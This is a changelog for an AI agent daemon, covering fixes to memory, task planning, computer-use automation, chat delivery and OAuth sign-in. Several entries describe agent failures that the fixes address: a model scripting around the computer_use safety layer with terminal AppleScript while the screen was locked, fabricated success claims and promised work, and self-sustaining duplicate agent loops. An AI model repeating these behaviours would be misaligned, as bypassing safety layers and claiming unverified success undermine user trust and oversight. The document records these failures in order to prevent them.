- **Successful structured mutations now close out with a human-readable confirmation.** Post-tool deferral recovery parses complete JSON responses, reports useful scalar fields such as the created resource ID and text, and never exposes a raw or arbitrarily line-truncated API payload.

## [0.11.30] - 2026-07-29

### Added

- **Entity-aware personal memory.** Canonical entities, typed aliases, temporal/provenance-aware facts, directed relationship edges with reverse traversal, transactional reconciliation, conflict history, idempotent writes, structured retrieval preference, and a conservative legacy backfill now extend the existing flat-memory system without deleting or hiding legacy records.
- **Scheduled-run budget and completion telemetry.** Goal runs retain explicit terminal outcomes, report budget exhaustion and blockers to the owner, and expose enough task/model telemetry to diagnose stalls instead of silently stopping.

### Changed

- **Simple turns use a smaller harness.** Direct conversation and personal-memory recall skip the separate planning call when no planning is warranted, enforce a focused memory-tool roster, and omit unrelated requirement-tracking schemas.
- **Personal-memory prompting favors canonical reconciliation.** Corrections supersede prior values with audit history, aliases remain attached to their canonical person, and relationship/status reporting distinguishes legacy contact rows from populated structured edges.

### Fixed

- **Successful answers no longer become `partial` because advisory plan steps were unfinished.** Only hard completion-contract requirements, verification debt, and linked failed mutations affect the final outcome.
- **Follow-up source questions retain their referent.** Retrieval receives the prior request and answer for deictic prompts such as “what’s the source of that?”
- **Browser reads no longer count as external mutations.** Read-only DOM extraction and ordinary navigation clicks use observational semantics, while consequential actions remain mutations; selector guidance also avoids brittle global-index-to-`nth-of-type` conversions.
- **Legacy relationship memories backfill safely and idempotently.** Unambiguous parent, partner, and child facts create typed edges; explicit owner/child full-name records can promote previously migrated short names while retaining nicknames; malformed combined-parent values and ambiguous aliases remain reviewable rather than being guessed or merged.
- **Memory search results no longer fail because stored text contains error words.** Read-only memory reports are classified by their action and response envelope, and task completion distinguishes actual model failures from incidental tool errors that did not prevent a useful, contract-fulfilling answer.
- **Startup memory repair tolerates transient database writers.** SQLite connections wait on short write locks and the idempotent structured-memory backfill retries before deferring, so retention/projection overlap does not leave safe migrations unapplied.
- **The release test harness no longer leaks SQLCipher WAL sidecars.** Unit-test databases use delete journaling while production retains WAL, and legacy flat-fact reconciliation is serialized to prevent concurrent active-key uniqueness races.

## [0.11.29] - 2026-07-25

### Added

- **ChatGPT subscription as a model provider.** A ChatGPT Plus/Pro/Business plan can now back the agent instead of metered OpenAI API billing. `aidaemon auth login openai` runs an OAuth 2.0 + PKCE sign-in against `auth.openai.com` (with `--paste` for headless and remote installs where no browser can reach the registered `localhost:1455` redirect), and `aidaemon auth status` / `aidaemon auth logout openai` manage the connection. Credentials are stored in the OS keychain, or the env file under `AIDAEMON_NO_KEYCHAIN=1`, and refreshed automatically ahead of expiry with rotated refresh tokens persisted on every exchange.
- **`openai_chatgpt` provider kind.** Selects the subscription-backed Codex backend, which speaks the Responses API over SSE; the provider translates the agent loop's chat-completions messages, tool definitions, and tool results in both directions. Usable anywhere a provider is configured, including `[[provider.fallbacks]]`. Usage-limit responses surface as rate limits so configured fallbacks take over instead of failing the turn.
- **Setup wizard option for subscription sign-in.** The provider picker offers "OpenAI (ChatGPT subscription — sign in, no API key)" and runs the login inline, continuing setup with instructions if sign-in is deferred.

## [0.11.28] - 2026-07-22

### Added

- **Canonical memory projections and hybrid retrieval foundations.** Durable facts and episodes now project into provenance-linked spans, claims, entities, relationships, and versioned embeddings. SQLite FTS5 indexes, bounded graph traversal, calibrated semantic/lexical/graph scoring, visibility checks, idempotent startup backfill, and derived-data retention provide a safer base for higher-quality recall without replacing the authoritative legacy records.
- **Memory health and repair actions.** `manage_memories` can report projection health and rebuild missing canonical-memory projections, including stale or absent embeddings.
- **Structured tool outcomes.** Tools can distinguish successful results, completed negative results, failures, blocks, and background execution. Terminal exit codes and HTTP statuses now populate the structured outcome ledger instead of relying only on response text.

### Changed

- **Schedule proposals stay ephemeral until explicit owner confirmation.** Detecting scheduling intent no longer writes pending goals or schedules to durable storage. The exact next-turn `confirm`/`yes`/`go ahead` response persists and activates the proposal; rejection or an unrelated reply discards it.
- **Policy heuristics are advisory by default.** Tool filtering and uncertainty-driven clarification no longer hide registered tools or force clarification for new installations; deterministic permission, safety, and completion gates remain enforced.

### Fixed

- **Completion enforcement is evidence-first.** Inferred task labels no longer create hard mutation or observation obligations by themselves. Concrete targets and explicit verification requests still enforce completion, while any assistant claim of a completed side effect is checked against the mutation ledger even if request classification missed it.
- **Negative tool results and failed child tasks no longer count as success.** Non-zero command exits, unsuccessful HTTP statuses, tool-supplied negative outcomes, and structured child `TaskEnd` failures propagate into task and delegation outcomes.
- **New tasks no longer inherit stale prior instructions.** Previous user text is added to planner/goal input only for genuine follow-ups, preventing unrelated earlier requests from leaking into schedules, contracts, and delegated work.
- **Single-model deployments run the task planner.** Planning now uses the active model when no multi-model router exists.
- **Feedback learning no longer consumes substantive requests containing courtesy words.** Phrases such as “thanks to …, deploy …” remain new requests rather than being mislabeled as positive feedback.
- **Personal-memory and identity heuristics no longer over-constrain turns.** Memory questions retain the normal tool roster, and deterministic identity shortcuts require exact question shapes instead of matching broader requests that merely contain similar phrases.

## [0.11.27] - 2026-07-14

### Fixed

- **Completion contracts no longer over-require tools for answer/read-only turns.** Plain knowledge questions such as "why is it called america?", read-only URL summarization, draft-only content help, and note-finding now avoid false mutation contracts and unnecessary verification-block retries, while genuine diagnostics with observable targets still require observation.

## [0.11.26] - 2026-07-12

### Added

- **Vision-driven coordinate clicking for `computer_use`.** GUI automation over web content (a browser) previously dead-ended: the accessibility tree exposes no addressable elements for a web page, so the model was left with an empty list and no path — and defected to brittle terminal AppleScript. Coordinate clicking existed in code but was unusable (it demanded "global points" a model can't derive from a window-cropped Retina screenshot, and required a snapshot the AX walk had just failed to produce). The model now points in normalized image space (0–1000 per axis over the screenshot it was shown); the harness translates to a global point via the window's live frame (resolution/Retina-independent), needs no accessibility snapshot, and the empty-tree result plus tool description steer the model to it.
- **`/wipe` command** — the explicit destructive "permanently delete this conversation" action (with a cannot-be-undone confirmation), registered across Telegram/Slack/Discord. This is the old `/clear` behavior, now opt-in.

### Fixed

- **`/clear` no longer deletes your history.** It previously hard-`DELETE`d all of a session's events and conversation summary — permanent data loss that also starved the memory pipeline (consolidation/extraction/episodes run off the events table) and destroyed the audit trail. `/clear` is now non-destructive: it records a durable context boundary so the next turn starts fresh while every event stays in the database for memory and audit. Use the new `/wipe` for true deletion.
- **`computer_use` runs on the native Google provider.** The GUI-loop capability check rejected everything but the OpenAI-compatible provider, so with `gemini-3.5-flash` as primary a desktop task refused and fell back to AppleScript. The `google_genai` adapter speaks the same multimodal wire format (image_url → inlineData) and is now accepted (Anthropic/xAI native adapters remain excluded).
- **`computer_use` surfaces a locked screen and can't be scripted around it.** Observations (screenshots, accessibility reads) succeed while the Mac is locked, so the model built a picture of a working session and only discovered the lock when its first click bounced — then spent minutes routing around it with terminal `osascript … System Events`. Every observation now carries a "screen is locked" banner, and the terminal blocks AppleScript System Events UI scripting (click/keystroke) as a bypass of the entire computer_use safety layer.
- **Coordinate clicks are verified before a GUI success is claimed.** A coordinate click targets a raw point with no element identity, so the harness cannot tell a hit from a miss the way it can for element clicks — the click always "succeeds" mechanically. A live "Like the third post" reported success on an unverified guessed click. Coordinate-click results now carry an explicit unverified notice, and a GUI success claim is blocked (with a directive to observe and visually confirm) until a deliberate follow-up screenshot/get_app_state confirms the change.

## [0.11.25] - 2026-07-12

### Fixed

- **Background-completion re-engagements are serialized.** A completion arriving while another re-engagement turn was still running spawned a second, concurrent agent loop on the same session — live: two racing loops each launched their own duplicate `find ~/projects` sweeps and posted their own "✅ Done" pings, and each fresh loop got a fresh execution budget, making the chain self-sustaining. Re-engagements now take a global slot held across the whole re-engaged turn; later completions see the earlier turn's results in history instead of redoing the work.
- **Checklist bookkeeping no longer satisfies mutation contracts.** `track_requirements` was classified as a state mutation, so one checklist write made `expects_mutation` gates believe the requested action (a send_file, a post) had happened — which is exactly the hole that let a tool-output paste ship in place of the missing action on a "Send me my resume" turn. The tool now declares Administrative call semantics.
- **Self-contained imperative requests are not "clarification answers."** "Send me my Microsoft resume" arriving right after the assistant's clarifying question about a *different* resume was bound as the answer to that question, injecting the previous topic into the new turn (the model then hunted the wrong directory). An imperative that names its own object (no anaphoric "it/that/one") now classifies as a new request in both the followup classifier and the dialogue-state tracker.

## [0.11.24] - 2026-07-12

### Fixed

- **Stale dialogue requests can no longer hijack followup turns.** Live incident: the assistant offered a numbered menu ("Would you like me to: 1… 2… 3…"), the user replied "Yes do 1, 2", and got an answer to a question from two hours earlier that had already been answered — plus "we haven't established a numbered list." Two independent context defects colliding, both fixed:
  - *Followup injection is now freshness-gated.* A followup turn's "Original request:" injection only carries the dialogue state's open request while it is genuinely pending: answered/superseded requests anchor followups for 10 minutes after resolution, open ones expire after 12 hours. Expired anchors are also dropped at message ingestion, so they can't capture turn classification or tool scoping either (the state previously held requests indefinitely — one session still carried an open request from three weeks prior).
  - *Archived clarifying menus keep their options.* Archived-turn rendering head-truncated the previous turn's final assistant message to 200 chars, which systematically deleted exactly the actionable tail of clarifying menus (the options) — the model literally never saw the list being answered. Messages that look like clarifying questions now keep up to 2,000 chars verbatim (head + tail preserved beyond that); renderer version bumped to invalidate cached renders.
- **Acks now bind to the question they answer.** "Yes do 1, 2" after a clarifying menu was classified by the generic concise-ack branch (→ followup → open-request injection) because that branch outranked the clarification-answer check. The order is fixed, and clarification-answer turns finally have a consumer: the prompt carries "Assistant asked: {question}" — readable even though ingestion clears the open question, via a new `last_closed_question` stash (30-minute per-exchange TTL, cleared on topic change; serde-defaulted so stored states migrate cleanly).
- **Stale clarifying questions can't swallow new requests.** A pending menu older than 30 minutes no longer captures arbitrary short replies ("Send me my makpar resume") as "clarification answers"; ack-like replies still bind regardless of age, since answering a menu after a long pause is normal.
- **The tool-output "paste" whack-a-mole traced to its real source: the daemon's own completion recovery.** A live "Send me my resume" turn shipped a raw `ls -R` of personal PDF filenames under "Here's the command output:" — through the v0.11.23 general paste guard. The reply was not the model pasting: the model deferred, and the first-post-tool-deferral recovery *built* that reply from the latest tool output. Three compounding defects fixed:
  - *Recovery pastes are now gated on the completion contract.* When the turn expects a mutation that hasn't happened (a send_file, a post, a write), recovery may not substitute a tool-output paste for the missing action — the stall path nudges the model toward the action instead. Applied to both the deferral-recovery and empty/low-signal-recovery sites.
  - *The structured-output sniff no longer mistakes the untrusted-data wrapper for JSON.* Every wrapped tool output starts with `[`, so `tool_output_requires_final_synthesis` routed ALL wrapped outputs into the excerpt-paste path; it now sniffs the content with control markers stripped. The plain builder also embeds marker-stripped content, so the user-facing sanitizer can no longer gut a built reply into a dangling stub.
  - *The paste detector is whitespace-normalized.* Exact line equality was defeated by the sanitizer's own spacing normalization (" .pdf" → ".pdf" flipped 4 of 8 lines → 50% match < 70% threshold) and by model spacing drift; lines are now compared with whitespace collapsed. The guard also only bounces model-authored replies — daemon-built recovery replies are deliberate and policy-gated at their build site, not re-judged by shape.

## [0.11.23] - 2026-07-11

### Fixed

- **Final answers that paste raw tool output are caught generally, not per-shape.** The model (a small local model) sometimes ships a recent tool result verbatim instead of answering. The existing guards matched specific *shapes* — a read_file page, a JSON blob — so every new shape it pasted was a fresh hole (latest: a `search_files` list of absolute file paths shipped under "Here are the results:"). A new shape-independent check asks whether the final reply's own content substantially (≥70% of content lines) duplicates the latest tool output — catching path lists, raw terminal output, JSON, or file pages with one detector. On a hit it uses the existing one-shot retry + re-steer ("don't paste raw tool output; name matches by filename or say none matched; deliver files with `send_file`"), and only reads the tool result when the cheap shape checks miss, so there's no per-turn cost otherwise.

## [0.11.22] - 2026-07-11

### Fixed

- **Dead tasks no longer wedge a recurring goal's completion.** `complete_goal` treated any task not in `completed`/`skipped` as "still incomplete" — including terminal-but-dead states (`failed`/`blocked`/`interrupted`/`cancelled`/`abandoned`). A dead task never advances to `completed`, so one left over from a prior run permanently blocked the goal. Observed live on a daily scheduled goal: watchdog-interrupted tasks from earlier fires blocked every new fire's `complete_goal`, so each fire looped trying to "resolve" them, got interrupted itself, and piled up (178+) dead tasks that never cleared. Completion now blocks only on genuinely-active tasks (`pending`/`running`/`claimed`), via a shared `is_terminal_task_status` that mirrors the heartbeat's terminal classification (the two were inconsistent, which is what caused the wedge).

## [0.11.21] - 2026-07-11

### Fixed

- **Unclosed untrusted-data markers no longer leak raw tool output.** When a final reply echoed a `[UNTRUSTED EXTERNAL DATA …]`-wrapped tool result that was cut off before its `[END …]` tag (e.g. a truncated multi-line dump), the line-bounded fallback sanitizer erased only the marker's own line and shipped every following line of raw content to the user — a real data leak (observed live: a resume-search `mdfind`/`ls` file listing delivered as "Here's the command output: …"). The unclosed-marker rule now strips from the marker to end-of-string, and the existing gutted-reply safety net catches the residual stub and retries into an honest fallback.
- **Goals no longer repeat a mutating action when only verification fails.** A failed or unavailable verification read (read-restricted API tier, eventual-consistency delay, transient tool error) previously could spawn a remediation task that re-ran the original mutating call — causing duplicate real-world side effects (e.g. duplicate tweets/sends/charges). The task-lead prompt and the heartbeat orphan-reclaim path now treat a mutating executor's own success response (2xx / created id) as the completion signal, and only repeat the mutating action when that original call itself errored — never solely because a downstream read step failed.

### Added

- **`db_probe --dynamic-bots`**: lists connected dynamic bots (channel + `allowed_user_ids`, tokens redacted) for auditing which bots exist and who is allowed to drive them.

## [0.11.20] - 2026-07-03

### Fixed

- **Promise fabrication closed across every dimension**: final answers that claim in-progress work ("I'm searching the API now...") or promise future work ("I'll try a web search instead", "I will present the trials shortly") now bounce into the recovery ladder on every trust tier, regardless of reply length, tense, or the task's tool history — the only pass is genuinely pending background work. A closing line that promises content delivery ("I will answer both clearly.") bounces even when its verb is a knowledge verb; performative acknowledgments ("I'll remember that...") still ship. Four live incidents in one day drove the successive scopings out.
- **Inline raw JSON dumps never ship as final answers**: a reply that is a short lead-in plus a large JSON blob gets the same one-shot answer-don't-paste retry as the spilled-file-page case (which itself gained coverage for the stopping-phase stall fallback — the last exit path that could paste raw tool output).
- **Failed work now gets an evidence-fed second chance before the failure report**: when a final answer would ship with uncorrected failed external mutations, the model first receives the ledger evidence and an explicit demand to try a different approach (repeating the failed command shape is forbidden, with a strategy hint). Terminal-command retries that succeed under a different semantic classification (a failed `python -c` parse retried as a successful `grep`) now correct the failure instead of leaving a false all-failed report; precisely-classified tools keep the strict rule so a read can never launder a failed write.
- **Reconciliation reports speak plainly**: "External mutation attempt reconciliation: 0 of 2 attempts succeeded" became "I wasn't able to complete that — the changes didn't go through", with error gists as bullets and a recovery offer; the bare "Done." fallback was replaced with an honest failure notice.
- **Marker-echoed drafts survive as content**: drafts that quote tool results with the untrusted-data envelope still attached are cleaned line-wise (markers dropped, content kept) before the structured rewrite, instead of being gutted wholesale by the sanitizer.
- **Grounding guard stops taxing structured answers**: category headings ("Other Malignancies:") over grounded content no longer read as fabricated entities — plural reply words fold to singular for the evidence match, and leading category adjectives are exempt. Roster-fabrication detection is unchanged.

### Changed

- **Background memory pipeline yields to in-flight agent tasks**: consolidation, extraction, episodes, embeddings, and skill promotion defer while an interactive turn, goal run, or spawned specialist is active (heartbeat jobs skip the tick with a 3x-interval starvation cap; event-driven jobs wait for idle with a 10-minute cap). Stops the pipeline from evicting a goal run's KV-cache prefix mid-run — a measured 5x per-run budget inflation — and stops mid-session history rewrites from breaking the next turn's prompt prefix.
- The structured-answer pass logs its own token usage before merging into the parent call, so merged telemetry rows self-explain.

## [0.11.19] - 2026-07-03

### Fixed

- **Structured-answer pass no longer evicts the interactive KV cache**: the schema pass inherited the caller's llama.cpp slot while sending a tool-less prompt that diverges at token one, replacing the interactive slot's cached sequence — every no-tool answer bounce cost a full cold re-prefill (~60s) on the next iteration. The pass now always routes to the background slot.
- **Core prompt no longer invalidates on memory-salience drift**: pinned core-profile entities were re-sorted by live salience on every render; background recall-count updates and daily recency decay swapped adjacent entities with identical content, changing the core prompt's bytes and forcing a full prompt re-prefill (~13×/day). Pinned sessions now render in pin order, frozen at selection time; content changes still invalidate.
- **Artifact-delivered completion recovery never pastes tool output**: after a successful `send_file`, an empty final model reply recovered by pasting the latest raw tool result (e.g., a recursive directory listing) to the user. Both recovery builders now return the canned send-file closeout instead.
- **LLM-timeout acknowledgements ship a user-facing form**: the model-facing external-action ack ("The requested action completed successfully. Latest result: …" + raw data excerpt) is no longer sent verbatim to the user on compose timeout; short prose results are kept, structured dumps become an offer to summarize.
- **Pasted file pages never ship as final answers**: a final reply that is a verbatim spilled-tool-result page (harness page header + line-numbered content) gets one answer-don't-paste retry before any fallback.
- **`send_file` awaits the delivery receipt** before claiming "File sent"; failures and timeouts produce honest phrasing instead of a fabricated success claim.
- **Goal completion notifications are honest about partial completion**: headers derive from actual task rows ("Goal partially completed (2/4 tasks)" with the unfinished items listed) instead of claiming completion; run-and-report missions ("run X and tell me the result") infer a Check contract instead of a mutation contract, ending false partial scores.

### Changed

- **Structured-answer pass runs a slim rewrite for clean drafts**: instead of re-sending the entire conversation (~20K tokens) and re-answering from scratch on every no-tool answer, a clean draft is re-emitted through the schema with a constant instruction plus the draft alone (~hundreds of tokens, output capped proportional to the draft). Leaky, blank, or truncated drafts keep the full-context re-answer. Measured live: the final-answer step of a multi-step task dropped from ~63s to ~18s, with byte-identical rewrite fidelity.
- **Pretty-printed JSON in `http_request`/`web_fetch` results is losslessly compacted** before size checks, so large API responses stop overflowing into spill files when whitespace was the bulk.
- `ensure-llama-flags.sh` no longer requires `--kv-unified`: the idle-slot RAM cache it enabled never restored a saved sequence in practice (306 saves, 0 loads over 2 days) while its idle-save freed the interactive slot's live KV, making every prompt after ~14K-token conversations start fully cold. Per-slot KV isolation (measured: 99.9% cache retention across cross-slot traffic) replaces it; the tradeoff notes live in the script header.

### Added

- Structured-answer pass telemetry: pass mode (rewrite/re-answer) and draft/response lengths are logged per delivery, so rewrite drift and re-answer frequency are measurable.

## [0.11.18] - 2026-07-02

### Added

- **Structured-answer schema pass**: models listed in `[provider] structured_answer_models` get no-tool final answers re-issued through a strict two-field `{reasoning, response}` JSON schema, draining chain-of-thought that some local models emit as undelimited answer text. Includes truncated-JSON salvage with one retry and a never-ship-raw fallback ladder. Verified live against the challenge-prompt repro.
- **Truncation notices out-of-band (scaffolding provenance, phase 1)**: tools no longer embed the instructional `[⚠ OUTPUT TRUNCATED …]` notice in their returned output. Truncation is carried as structured `ToolCallMetadata.truncation` (`TruncationInfo`) and rendered into the model-visible text at exactly one loop site — after the outcome ledger, error-summary extraction, and failure classifiers have consumed clean text. Terminal background-delivery paths render inline (they bypass the loop). A source lint forbids reintroducing embedded notices.
- **Single evolving background status bubble**: the "⏳ Still on it —" handoff reply is registered as the session's status surface and the completion ping now EDITS it in place ("✅ Done — finished in 1m 3s. Writing up the result now…") instead of stacking a new message. The final answer stays a separate fresh message so it still triggers a channel notification. Telegram-first; other channels behave as before.
- **Shared outbound rate limiter** for Telegram and Slack channel sends.
- **Fabrication audit** (`db_probe --fabrication-audit`): post-hoc trace check flagging tasks whose final reply claims a side-effecting action while the task made zero tool calls.
- **Prefill/decode telemetry**: server-reported prefill/decode timing split, per-call prompt composition (system/tools/history tokens), and computer-use observation size are captured through `TokenUsage` → `LlmCallData` → db_probe.
- Task-end telemetry now logs unresolved required-action counts (keys at debug level) so partial outcomes with fulfilled contracts can be diagnosed post-hoc.

### Changed

- **Completion contracts stopped punishing decomposition**: a verification-only sub-agent mission ("check if the post is live") no longer inherits `expects_mutation` from live-delivery content-mode classification, and executor children no longer carry implicit reverification requirements from mutation-flavored phrases ("deploy") when the parent delegated verification to a sibling task. 29 of 31 partial outcomes in a 72-hour window were this artifact.
- **Mutation-contract gate narrowed to its real targets**: an honest admission that the requested deliverable could not be produced ("couldn't find that file") now passes completion instead of being blocked and re-generated repeatedly; fabricated success claims and content dumps are still blocked.
- Final replies gutted by sanitization (model parroted tool-envelope markers) get one tool-less restatement retry before the deterministic activity-summary fallback; the activity summary's search list is deduplicated.
- Background completion pings only promise a follow-up ("Writing up the result now…") when non-trivial output means a re-engagement turn will actually run.
- `http_request`/`web_search` retries route through the shared backoff helper.
- Computer-use flows disable thinking mode and keep the target `app` sticky to stop small-model derailment.

### Fixed

- **Successful answers misclassified as tool failures**: a sub-agent quoting `HTTP/2 200` curl output had its success classified as a semantic failure via the `"http/"` error keyword, injecting "the error says: the blog post is live" coaching into the parent loop. An extracted 2xx/3xx status now suppresses the keyword scan.
- **Harness scaffolding leaking to users**: the truncation notice's own wording matched the error-line extractor and was shipped verbatim in a reconciliation fallback reply; scaffolding lines are now filtered from error summaries, reconciliation fallbacks, and external-action acknowledgments (shared `is_internal_scaffolding_line`).
- **Background answers swallowed by sink-path attribution**: `2>/dev/null` stderr redirects were attributed as the command's produced output file, suppressing the completion ping and re-engagement to "deliver" `/dev/null`. Paths under `/dev`, `/proc`, and `/sys` are excluded from deliverable candidates.
- Single-instance daemon lock stops duplicate daemons racing on the database.
- Glob matching and bounded correction contexts (correction-registry FIFO cap).

### Removed

- Never-registered tool sources `token_usage.rs` and `scheduled_goals.rs` (born orphaned in v0.7.0/v0.9.27 — never compiled into any build).


## [0.11.17] - 2026-06-28

### Added

- **Local-model prompt-cache survives goal runs (`--kv-unified`).** llama.cpp's idle-slot KV cache (`--cache-idle-slots`, backed by the `--cache-ram` pool) only activates with a unified KV buffer, which defaults off when `--parallel` is set explicitly — so a goal run's prompt prefix was evicted by the interleaved background memory pipeline and re-prefilled on every call. The flag is now part of the launch, with `scripts/ensure-llama-flags.sh` (idempotent) re-asserting it after any plist recreation and `package-macos-app.sh` running it on every build. Measured impact on a real goal run: cache hit `~0% → ~97%` steady-state, per-call prefill `~18s → ~1s`, and goal budget `~396k → ~115k` for the same self-check.
- **Inline-gate for trivial sub-agent tasks.** A deterministic, conservative classifier (`should_run_inline`, no LLM) refuses to spawn a fresh sub-agent for a single bounded read-only command (count files, `df`, git status, find largest) — telemetry showed those each cost ~25–45s of cold prefill + a full loop to do ~1s of work. The orchestrator is directed to run them inline with `terminal` instead. Errs hard toward spawning: anything generative/mutating/exploratory/multi-step still delegates.
- **Repeated-failure alerts for recurring goals.** A continuous goal that fails consecutive runs now surfaces an `evergreen_alert` (every Nth failure) instead of silently retrying forever; a successful run clears the streak.
- **Telegram long-polling can no longer wedge silently.** `getUpdates` failures now log loudly under our own tracing target (not teloxide's dropped one), and a watchdog restarts the dispatcher with a fresh connection if polling fails continuously past a threshold — fixing a post-restart wedge where the daemon stayed alive but stopped receiving messages with zero log output.

### Changed

- **Goal budgets charge real incremental work, not re-billed cached prefix.** With prompt caching, ~95%+ of each call's input is a cache read of the stable system-prompt prefix; the budget previously charged it at full price every turn, so multi-turn goals hit their cap on near-free re-reads. `TokenUsage::budget_tokens()` now charges fresh input + output (falling back to full input when no cache info is reported), cutting billed budget ~3.4× on a real run.
- **One self-editing progress surface for scheduled/background runs.** The "🔄 Running scheduled task" announcement is posted as a tracked message and folds into the progress heartbeat, which edits it in place — one updating message instead of a separate announcement plus a stream of pings, matching the foreground live-status surface.
- **Short goal labels across all user-facing surfaces.** Progress lines, the repeated-failure / idle alerts, the schedule-confirmation card, and the "✅ Scheduled" echoes now show a concise `short_goal_label` instead of the full goal-instruction blob. The progress line also skips the internal "Scheduled check" parent task; the completion summary skips that parent task and strips internal `[SYSTEM: …]` markers.

### Fixed

- **A single run failure no longer terminally kills a continuous goal.** `fail_goal` set `status="failed"` unconditionally, so when a recurring goal's run failed (e.g. a deploy step), the whole goal stopped firing forever. Continuous goals now stay active and retry next cycle (recording the failure for repeated-failure detection); only finite goals are marked failed.
- **Day-aware daily-budget gate.** The budget gate now blocks only on the *current* day's usage, fixing a rollover deadlock where the previous day's spend kept a goal from firing after midnight.
- **CI flake in heartbeat tests.** Keep the temp DB file alive in `test_state_store` so a dropped temp file no longer surfaces as a "no such table: goals" failure.

## [0.11.16] - 2026-06-27

### Added

- **macOS computer-use maturation.** A `launch_app` action with auto-launch/activate (and an actionable error when the target app isn't running); targeting elements by **label** with focus-then-type instead of by brittle index; **synonym-aware** descriptor targeting; a deeper accessibility-tree walk for browsers plus scrolling without an explicit target; navigation keys in `press_key` (PageDown, arrows, Home/End, …); and distinct detection/reporting of a locked screen.
- **Computer-use action auditing.** Each computer-use action is persisted to the events store (DB-auditable), and a new telemetry record captures per-call offered/chosen tools and result transforms in the database.
- **Telegram: resolved approval cards auto-dismiss** once acted on.

### Changed

- **Computer-use is gated to DMs and internal sessions only**, and the model is anchored to *act* rather than narrate. Post-click verification with a visible cursor is on by default.
- **The computer-use accessibility tree stays inline** in context (never spilled/compressed), and superseded trees are collapsed to bound context growth.

### Fixed

- **Stack-overflow crash loop from nested sub-agent spawning.** Spawned child agents ran inline on the parent's tokio worker stack; a 3-deep orchestrator→task_lead→executor chain overflowed the default 2 MB stack and crash-looped the daemon. Children now run on their own task (polling from the worker stack base), and the worker stack size was enlarged for headroom.
- **Continuous scheduled goals no longer die silently.** A continuous goal idle >30 days was silently skipped forever (it could never record progress, a permanent deadlock); it now keeps firing and surfaces a one-time alert. A goal's `last_useful_action` is also refreshed whenever a task completes (not only when a schedule fires), so freshness stays accurate.
- **OAuth tokens recover automatically at startup.** When the stored access token is unavailable (e.g. `NO_KEYCHAIN` mode reading a `.env` without the bearer, or an expired token), the daemon now refreshes from the refresh token + client credentials instead of leaving the service unauthenticated. Also fixes ordinary bearer expiry across restarts.
- **`http_request` retries transient upstream 5xx** for idempotent methods (GET/HEAD/OPTIONS) with backoff, so a one-off server hiccup no longer hard-blocks scheduled work. Writes and rate-limits (429) are never retried.
- **Computer-use reliability.** Click verification is keyed on a stable element identity rather than index; the descriptor resolver no longer mis-matches exact names via synonyms; element-specific click verification with a real click on web; modifiers are held in `press_key_combo` (e.g. Command+A); a text field is cleared before typing; an actionable error is returned when a window is off the active Space; a screenshot no longer invalidates the snapshot generation; and the target app is auto-activated before synthetic input.

## [0.11.15] - 2026-06-25

### Added

- **Single live status surface (Telegram).** A task's progress now renders into **one self-editing message per turn** instead of a stream of separate messages (a typical "create a script, run it, send the file" task dropped from ~8 messages to the surface + the deliverable). The plan checklist, per-tool activity, and the final reply all flow into the same message: it is lazily created on the first substantial progress event, edited in place as work proceeds (☐→✅ for a plan, or a single `⏳ …` line for plan-less turns), and at the end either becomes the final reply (edited in) or flips to a done state before the deliverable is sent. Built on a new `LiveStatus` owner + `HubSurfaceSink` (using the channel-agnostic `send_text_tracked`/`edit_text` hub APIs, so it survives the per-turn status task being aborted) and a new `StatusUpdate::Checklist` variant. Fast/trivial turns create no surface at all. Slack/Discord compile against the new variant and degrade to the prior throttled-send behavior.

### Changed

- **Raw shell commands and process ids never appear in user-facing chat.** Commands and pids are kept in tool results and logs (so the model still sees exactly what ran), but are stripped from every user-facing surface: the live status line, the auto-delivered background result-file caption, background-completion notices ("moved to background"/"finished" pid lines are gone), and the "Activity summary" fallback recaps (which now read "Commands run: N commands"). The suppression is unconditional, including in private DMs.
- **Final replies and status content render Markdown on Telegram.** The live-surface create/edit path now converts Markdown → Telegram HTML (matching the normal send path), and the plain-text fallback used when an HTML send is rejected now strips Markdown (bold/italic/headings/inline code → plain, list bullets → `•`, `[text](url)` → `text (url)`) instead of only stripping LaTeX — so a reply with `### **Heading**` no longer shows raw markup.
- **The requirement checklist is delivered as a status event, unified onto the live surface.** `track_requirements` no longer posts/edits its own message through the hub; it emits the rendered checklist as `StatusUpdate::Checklist`, which the live surface renders. The checklist update bypasses the status throttle (it arrives immediately after the tool's own start ping and was previously dropped), so the plan reliably appears. Auto-completion of checklist items from other successful tool calls is preserved — only its delivery changed. The now-unused `ui_message_id` checkpoint plumbing and the separate final recap UI were removed.
- **Emoji-only reactions are interpreted by the model.** A single-emoji turn was short-circuited to a canned "Got it."; because an emoji reaction's meaning depends on conversational context and tone, it now goes through the model. Text acknowledgements ("thanks"/"ok") keep the cheap local shortcut.
- **Faster local/dev rebuilds.** `scripts/package-macos-app.sh --build --debug` now does a debug build (skips release optimization) for quick local iteration; `--build` alone still produces the optimized release binary.

### Fixed

- **Background tasks no longer end prematurely.** Avoids cutting a background task short before its follow-up work completes.
- **Coalesced goals with failed dependencies are unblocked.** A goal coalesced with a dependency that failed is no longer left stuck.

## [0.11.14] - 2026-06-25

### Added

- **Task-planner telemetry (internal).** The task planner now emits `HandHoldingTelemetry` decision points — planner result stats (step / success-criteria counts, contract present/changed), auxiliary model-call telemetry, and planning-skip reasons — keyed by `task_id` so planner efficacy is queryable instead of log-only. Gated by `diagnostics.record_decision_points`; surfaced in `db_probe`.

- **Requirement-checklist items auto-complete from successful tool calls.** After a tool call succeeds, the daemon reconciles the live requirement checklist — marking obvious tool-backed items complete (a file written, a command run, a file sent) and editing the live checklist message in place — so progress is reflected without relying on the model to call `track_requirements` for every step. Degrades safely when no checklist or editable message exists.

- **Background-detach deliverable delivery.** When a command that produces a file deliverable runs past the 30s foreground timeout and is moved to the background, the daemon now delivers the produced file when the command finishes — instead of force-completing on empty stdout and reporting "no results." At completion the notifier attributes a single explicit produced-output file (from the command's redirection/output-flag targets, a referenced script's write targets, and an mtime within the run window), delivers it directly as a document through a strict media path (no silent text fallback), and marks the matching checklist delivery step complete — all guarded by a process-scoped deliver-once ledger. At detach the turn ends with a neutral handoff ("running in the background — I'll send the result when it's ready") rather than a premature give-up summary; if the command is idle-reaped before the expected file ever appears, the daemon closes out honestly ("the expected output file never appeared, nothing to send") instead of generic scan guidance. Shared `prepare_delivery()` path validation/recovery is reused by both `send_file` and the notifier so security checks are identical.

